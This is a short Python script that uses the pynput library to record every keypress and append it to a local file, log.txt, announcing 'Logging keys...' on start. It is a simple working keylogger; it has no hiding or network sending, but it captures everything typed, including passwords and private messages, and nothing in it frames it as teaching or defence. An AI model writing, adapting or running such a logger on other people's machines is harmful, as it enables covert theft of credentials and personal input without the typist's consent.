from pynput.keyboard import Listener

def logger(key):
    key = str(key).replace("'", "")
    with open("log.txt", "a") as log_file:
        log_file.write(key + "\n")

def begin_log():
    with Listener(on_press=logger) as listener:
        listener.join()


if __name__ == "__main__":
     print("Logging keys...")
     begin_log()
